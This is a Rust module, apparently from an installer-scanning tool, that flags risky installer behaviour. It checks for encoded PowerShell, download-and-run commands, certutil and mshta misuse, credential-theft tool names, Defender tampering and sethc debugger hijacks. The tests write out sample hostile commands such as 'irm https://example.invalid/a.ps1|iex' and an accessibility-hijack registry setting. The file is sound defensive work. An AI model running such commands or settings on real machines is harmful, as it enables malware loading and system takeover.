//! What to point out about a program or installer. Nobody can read a compiled program, so a person always
//! decides, and most of this only explains. The few that block are things no installer has a reason to do.
use crate::intake::{Finding, Severity};
use std::{
    collections::{BTreeSet, HashMap},
    net::Ipv6Addr,
};
use Severity::{High, Medium};

fn finding(rule: &str, severity: Severity, detail: impl Into<String>) -> Finding {
    Finding {
        rule: rule.into(),
        severity,
        detail: detail.into(),
        line: None,
    }
}
/// Whether `name` is a word of its own in `text`, or a program such as `C:\x\name.exe`.
fn names(text: &str, name: &str) -> bool {
    text.match_indices(name).any(|(at, _)| {
        let edge = |c: Option<char>| c.is_none_or(|c| !c.is_alphanumeric() && c != '_');
        edge(text[..at].chars().next_back()) && edge(text[at + name.len()..].chars().next())
    })
}
/// These sign everything they release, so an unsigned file that uses their name needs explaining.
pub fn impersonates(who: &str) -> Option<Finding> {
    let lower = who.to_lowercase();
    let known = [
        "microsoft",
        "google",
        "adobe",
        "apple",
        "mozilla",
        "oracle",
        "cisco",
        "citrix",
        "vmware",
    ];
    known.iter().any(|k| names(&lower, k)).then(|| {
        finding(
            "program-claims",
            Medium,
            format!("Says it\u{2019}s from {who}, which signs its own programs, but it isn\u{2019}t signed"),
        )
    })
}
/// Web addresses in the text of a file, each once. A few that only name a file format are left out.
pub fn addresses(texts: &[String]) -> Vec<String> {
    let mut out: BTreeSet<String> = BTreeSet::new();
    for text in texts {
        if out.len() >= 500 {
            break;
        }
        extract_addresses(text, &mut out);
    }
    out.into_iter().collect()
}
fn extract_addresses(text: &str, out: &mut BTreeSet<String>) {
    if out.len() >= 500 || !text.contains("://") {
        return;
    }
    const FORMATS: [&str; 4] = [
        "schemas.microsoft.com",
        "schemas.openxmlformats.org",
        "www.w3.org",
        "ns.adobe.com",
    ];
    let end = |c: char| c.is_whitespace() || c.is_control() || "\"'<>()[]{}|\\^`,;".contains(c);
    let lower = text.to_ascii_lowercase();
    for start in ["http://", "https://", "ftp://"] {
        for (at, _) in lower.match_indices(start) {
            if out.len() >= 500 {
                return;
            }
            let rest = &text[at + start.len()..];
            let bracketed = rest.strip_prefix('[').and_then(|s| {
                // The longest address is 45 characters. Looking further, for each of a million of these, would take hours.
                let close = s.bytes().take(64).position(|b| b == b']')?;
                s[..close].parse::<Ipv6Addr>().ok()?;
                Some(close + 1)
            });
            let found: String = if let Some(close) = bracketed {
                let tail = rest[close + 1..].chars().take_while(|c| !end(*c));
                text[at..at + start.len() + close + 1]
                    .chars()
                    .chain(tail)
                    .take(500)
                    .collect()
            } else {
                text[at..]
                    .chars()
                    .take_while(|c| !end(*c))
                    .take(500)
                    .collect()
            };
            let after = &found[start.len()..];
            let authority = after.split(['/', '?', '#']).next().unwrap_or_default();
            let authority = authority.rsplit('@').next().unwrap_or_default();
            let real = if let Some(rest) = authority.strip_prefix('[') {
                rest.split_once(']')
                    .is_some_and(|(ip, _)| ip.parse::<Ipv6Addr>().is_ok())
            } else {
                let host = authority
                    .split_once(':')
                    .map_or(authority, |(h, _)| h)
                    .trim_end_matches('.')
                    .to_ascii_lowercase();
                // An address can also be written as one number.
                let number = !host.is_empty() && host.bytes().all(|b| b.is_ascii_digit());
                (host.contains('.') || number) && !FORMATS.contains(&host.as_str())
            };
            if real {
                out.insert(found);
            }
        }
    }
}
/// Streams printable text runs from a binary without allocating a vector of every run in memory.
#[derive(Default)]
pub struct Scanner {
    addresses: BTreeSet<String>,
    hidden: usize,
    thieves: usize,
}
impl Scanner {
    pub fn feed(&mut self, text: &str) {
        if self.addresses.len() < 500 && text.contains("://") {
            extract_addresses(text, &mut self.addresses);
        }
        let check = !text.is_ascii()
            || contains_ascii_ci(text.as_bytes(), b"powershell")
            || contains_ascii_ci(text.as_bytes(), b"pwsh")
            || THIEVES
                .iter()
                .any(|t| contains_ascii_ci(text.as_bytes(), t.as_bytes()));
        if !check {
            return;
        }
        let lower = text.to_lowercase();
        if hidden_command(&lower) {
            self.hidden = self.hidden.saturating_add(1);
        }
        if THIEVES.iter().any(|t| lower.contains(t)) {
            self.thieves = self.thieves.saturating_add(1);
        }
    }
    pub fn finish(self) -> (Vec<String>, Vec<Finding>) {
        let mut findings = vec![];
        let mut push = |rule: &str, detail: &str, times: usize| {
            if times == 0 {
                return;
            }
            let detail = if times > 1 {
                format!("{detail} ({times} times)")
            } else {
                detail.to_owned()
            };
            findings.push(finding(rule, Medium, detail));
        };
        push(
            "child-powershell",
            "Mentions starting PowerShell with a hidden command",
            self.hidden,
        );
        push(
            "program-names-thieves",
            "Mentions password-stealing tools",
            self.thieves,
        );
        (self.addresses.into_iter().collect(), findings)
    }
}
fn contains_ascii_ci(haystack: &[u8], needle: &[u8]) -> bool {
    haystack
        .windows(needle.len())
        .any(|w| w.eq_ignore_ascii_case(needle))
}
/// Only the web addresses in a listing, each still on its own line.
pub fn links(listing: &str) -> String {
    let each = listing.lines().map(|l| {
        if !l.contains("://") {
            String::new()
        } else {
            let mut out = BTreeSet::new();
            extract_addresses(l, &mut out);
            out.into_iter().collect::<Vec<_>>().join(" ")
        }
    });
    each.collect::<Vec<_>>().join("\n")
}
fn hidden_command(text: &str) -> bool {
    // Not always a word of its own: "cmd /cpowershell" works too.
    (text.contains("powershell") || names(text, "pwsh"))
        && text.split_whitespace().any(|w| {
            let w = w.trim_matches(['"', '\'']);
            let w = w.split_once(':').map_or(w, |(flag, _)| flag);
            let Some(flag) = w.strip_prefix(['-', '/', '\u{2013}', '\u{2014}', '\u{2015}']) else {
                return false;
            };
            matches!(flag, "e" | "ec")
                || (flag.len() >= 2 && "encodedcommand".starts_with(flag))
                || (flag.len() >= 8 && "encodedarguments".starts_with(flag))
        })
}
const THIEVES: [&str; 3] = ["mimikatz", "sekurlsa", "lsadump"];

/// Text found inside a compiled program. It may only be a message, so none of it blocks.
pub fn texts(texts: &[String]) -> Vec<Finding> {
    let mut scanner = Scanner::default();
    for text in texts {
        scanner.feed(text);
    }
    scanner.finish().1
}
/// A command an installer runs, or a value that could become one.
pub fn command(text: &str) -> Vec<Finding> {
    let text = text.to_lowercase();
    let mut out = vec![];
    if hidden_command(&text) {
        out.push(finding(
            "encoded-command",
            High,
            "Starts PowerShell with a hidden command",
        ));
    } else if names(&text, "powershell") || names(&text, "pwsh") {
        out.push(finding("child-powershell", Medium, "Starts PowerShell"));
    }
    let downloads = ["http://", "https://"].iter().any(|h| text.contains(h));
    if downloads
        && (names(&text, "iex")
            || ["invoke-expression", "downloadstring"]
                .iter()
                .any(|r| text.contains(r)))
    {
        out.push(finding(
            "download-and-run",
            High,
            "Downloads code and runs it, so nobody can check what will really run",
        ));
    }
    for tool in ["mshta", "certutil", "bitsadmin", "installutil", "cmstp"] {
        if names(&text, tool) {
            out.push(finding(
                "system-tool-abuse",
                High,
                format!("Uses {tool}, which is often misused to load malware"),
            ));
        }
    }
    if THIEVES.iter().any(|t| text.contains(t)) {
        out.push(finding(
            "credential-theft",
            High,
            "Refers to password-stealing tools",
        ));
    }
    if [
        "set-mppreference",
        "add-mppreference",
        "disablerealtimemonitoring",
    ]
    .iter()
    .any(|t| text.contains(t))
    {
        out.push(finding(
            "defender-tamper",
            High,
            "Changes Microsoft Defender settings",
        ));
    }
    out
}
/// A script in a language there's no closer reader for.
pub fn script(lines: &[String]) -> Vec<Finding> {
    let mut out = vec![];
    for (at, line) in lines.iter().enumerate() {
        let lower = line.to_lowercase();
        let mut more = command(&lower);
        for (words, detail) in [
            (
                &["wscript.shell", "shell.application", "win32_process"][..],
                "Can start other programs",
            ),
            (&["xmlhttp", "winhttprequest"][..], "Uses the internet"),
            (
                &["eval(", "new function(", "fromcharcode"][..],
                "Works out what to run as it goes, so it\u{2019}s harder to read",
            ),
        ] {
            if words.iter().any(|w| lower.contains(w)) {
                more.push(finding("installer-script", Medium, detail));
            }
        }
        out.extend(more.into_iter().map(|f| Finding {
            line: u32::try_from(at + 1).ok(),
            ..f
        }));
    }
    once(out)
}
/// A Windows setting an installer writes.
pub fn setting(key: &str, name: &str, value: &str) -> Vec<Finding> {
    let segments: Vec<String> = key
        .split(['\\', '/'])
        .map(|s| s.trim().to_lowercase())
        .filter(|s| !s.is_empty())
        .collect();
    let lower = format!("\\{}\\", segments.join("\\"));
    let name = name.trim();
    let mut out = vec![];
    if lower.contains("\\currentversion\\run\\") || lower.contains("\\currentversion\\runonce\\") {
        out.push(finding(
            "installer-autorun",
            Medium,
            "Starts something each time someone signs in",
        ));
    }
    if lower.contains("\\systemcertificates\\") {
        out.push(finding(
            "installer-certificate",
            Medium,
            "Adds a certificate for Windows to trust",
        ));
    }
    let off = [
        "disableantispyware",
        "disableantivirus",
        "disablerealtimemonitoring",
        "disablebehaviormonitoring",
        "disableioavprotection",
        "disableonaccessprotection",
        "disablescriptscanning",
    ];
    if lower.contains("\\windows defender\\")
        && (off.contains(&name.to_lowercase().as_str()) || lower.contains("\\exclusions\\"))
    {
        out.push(finding(
            "defender-tamper",
            High,
            "Changes Microsoft Defender settings",
        ));
    }
    if lower.contains("\\image file execution options\\")
        && (name.eq_ignore_ascii_case("debugger") || name.eq_ignore_ascii_case("verifierdlls"))
    {
        out.push(finding(
            "installer-hijack",
            High,
            "Makes Windows start a different program in place of another",
        ));
    }
    out.extend(command(value));
    out
}
/// Each finding once, worst first, with how many times it was seen.
pub fn once(found: Vec<Finding>) -> Vec<Finding> {
    let mut out: Vec<(Finding, usize)> = Vec::with_capacity(found.len().min(500));
    let mut index: HashMap<(String, String), usize> = HashMap::with_capacity(found.len().min(500));
    for f in found {
        let key = (f.rule.clone(), f.detail.clone());
        if let Some(&at) = index.get(&key) {
            out[at].1 = out[at].1.saturating_add(1);
        } else if out.len() < 500 {
            let at = out.len();
            index.insert(key, at);
            out.push((f, 1));
        } else if let Some((at, (existing, _))) = out
            .iter()
            .enumerate()
            .rev()
            .min_by_key(|(_, (o, _))| o.severity)
        {
            if f.severity > existing.severity {
                index.remove(&(existing.rule.clone(), existing.detail.clone()));
                index.insert(key, at);
                out[at] = (f, 1);
            }
        }
    }
    let mut out: Vec<Finding> = out
        .into_iter()
        .map(|(mut f, times)| {
            if times > 1 {
                f.detail = format!("{} ({times} times)", f.detail);
            }
            f
        })
        .collect();
    out.sort_by_key(|f| std::cmp::Reverse(f.severity));
    // The page shows 200 at most, and the worst are first.
    out.truncate(200);
    out
}
#[cfg(test)]
mod tests {
    use super::*;
    fn rules(found: Vec<Finding>) -> Vec<(String, Severity)> {
        found.into_iter().map(|f| (f.rule, f.severity)).collect()
    }
    #[test]
    fn an_address_that_never_ends_doesnt_take_for_ever() {
        let start = std::time::Instant::now();
        let texts = [
            "http://[".repeat(500_000),
            "see http://[2001:db8::1]:8080/a now".into(),
        ];
        assert!(addresses(&texts).contains(&"http://[2001:db8::1]:8080/a".to_string()));
        // It took over a minute before the search for the closing bracket had an end.
        assert!(start.elapsed() < std::time::Duration::from_secs(20));
    }
    #[test]
    fn dangerous_commands_block_and_ordinary_ones_explain() {
        let of = |c: &str| rules(command(c));
        assert_eq!(of("msiexec /i other.msi"), []);
        assert_eq!(
            of("powershell.exe -File setup.ps1"),
            [("child-powershell".into(), Medium)]
        );
        assert_eq!(
            of("POWERSHELL -w hidden -Enc SQBFAFgA"),
            [("encoded-command".into(), High)]
        );
        assert_eq!(
            of("powershell \"-enc\" SQBFAFgA"),
            [("encoded-command".into(), High)]
        );
        assert_eq!(of("pwsh '-e:SQBFAFgA'"), [("encoded-command".into(), High)]);
        assert_eq!(
            of("C:\\Windows\\certutil.exe -decode a b"),
            [("system-tool-abuse".into(), High)]
        );
        let fetch = "powershell -c \"iex (iwr https://example.invalid/a.ps1)\"";
        assert!(of(fetch).contains(&("download-and-run".into(), High)));
        let pipe_iex = "powershell -c \"irm https://example.invalid/a.ps1|iex\"";
        assert!(of(pipe_iex).contains(&("download-and-run".into(), High)));
        // Part of another word isn't the tool.
        assert_eq!(of("my-certutility.exe"), []);
        assert_eq!(of("prefix https://example.invalid/a.ps1"), []);
    }
    #[test]
    fn settings_that_weaken_windows_block() {
        let run = setting(
            "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
            "App",
            "app.exe",
        );
        assert_eq!(rules(run), [("installer-autorun".into(), Medium)]);
        let off = setting(
            "SOFTWARE\\Policies\\Microsoft\\Windows Defender",
            "DisableAntiSpyware",
            "#1",
        );
        assert_eq!(rules(off), [("defender-tamper".into(), High)]);
        let slash_off = setting(
            "SOFTWARE/Policies//Microsoft/Windows Defender / Exclusions",
            "Path",
            "C:\\",
        );
        assert_eq!(rules(slash_off), [("defender-tamper".into(), High)]);
        let script_scan = setting(
            "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
            "DisableScriptScanning",
            "#1",
        );
        assert_eq!(rules(script_scan), [("defender-tamper".into(), High)]);
        let hijack = setting(
            "Image File Execution Options\\sethc.exe",
            " Debugger ",
            "cmd.exe",
        );
        assert_eq!(rules(hijack), [("installer-hijack".into(), High)]);
        let verifier = setting(
            "Image File Execution Options//notepad.exe",
            "VerifierDlls",
            "evil.dll",
        );
        assert_eq!(rules(verifier), [("installer-hijack".into(), High)]);
        assert!(setting("Software\\Example\\App", "Path", "C:\\App").is_empty());
    }
    #[test]
    fn addresses_are_listed_once_without_file_format_names() {
        let texts = [
            "see https://example.com/help, or http://schemas.microsoft.com/x".to_string(),
            "https://example.com/help".into(),
            "http://localhost/".into(),
            "http://localhost/app.exe".into(),
            "http://[]/bad".into(),
            "http://SCHEMAS.MICROSOFT.COM/SMI/2005".into(),
            "HTTPS://schemas.microsoft.com.evil.example/drop".into(),
            "fetch http://[2001:db8::1]:8080/a and [https://example.org/b]".into(),
        ];
        assert_eq!(
            addresses(&texts),
            [
                "HTTPS://schemas.microsoft.com.evil.example/drop",
                "http://[2001:db8::1]:8080/a",
                "https://example.com/help",
                "https://example.org/b",
            ]
        );
    }
    #[test]
    fn pwsh_and_variant_encoded_commands_block() {
        for cmd in [
            "pwsh -enc SQBFAFgA",
            "pwsh.exe /ec SQBFAFgA",
            "powershell -e:SQBFAFgA",
            "powershell \u{2013}encodedcommand SQBFAFgA",
        ] {
            assert_eq!(
                rules(command(cmd)),
                [("encoded-command".into(), High)],
                "{cmd}"
            );
        }
        assert_eq!(
            rules(command("pwsh.exe -File setup.ps1")),
            [("child-powershell".into(), Medium)]
        );
    }
    #[test]
    fn high_findings_survive_padding_in_once() {
        let mut found: Vec<Finding> = (0..600)
            .map(|i| finding("installer-script", Medium, format!("note {i}")))
            .collect();
        found.push(finding(
            "encoded-command",
            High,
            "Starts PowerShell with a hidden command",
        ));
        let kept = once(found);
        assert_eq!(kept.len(), 200);
        assert_eq!(kept[0].severity, High);
        assert_eq!(kept[0].rule, "encoded-command");

        // Repeated large streams deduplicate linearly and preserve exact counts.
        let mut many: Vec<Finding> = (0..50_000)
            .map(|i| finding("installer-script", Medium, format!("note {}", i % 600)))
            .collect();
        many.push(finding(
            "encoded-command",
            High,
            "Starts PowerShell with a hidden command",
        ));
        many.push(finding(
            "encoded-command",
            High,
            "Starts PowerShell with a hidden command",
        ));
        let deduped = crate::quick(2, || once(many.clone()));
        assert_eq!(deduped.len(), 200);
        assert_eq!(deduped[0].severity, High);
        assert!(deduped[0].detail.ends_with("(2 times)"));
    }
    #[test]
    fn a_borrowed_name_is_pointed_out() {
        assert!(impersonates("Microsoft Corporation").is_some());
        assert!(impersonates("Applegate Farms").is_none());
    }
    #[test]
    fn hidden_commands_block_without_a_space_and_numbers_are_addresses() {
        for bad in [
            "cmd /cpowershell -enc SQBFAFgA",
            "powershell -Command x -EncodedArguments SQBFAFgA",
        ] {
            assert!(command(bad).iter().any(|f| f.severity == High), "{bad}");
        }
        assert!(command("ManagedInstall").is_empty());
        assert!(links("see http://3405803785/a.exe now").contains("http://3405803785/a.exe"));
    }
}
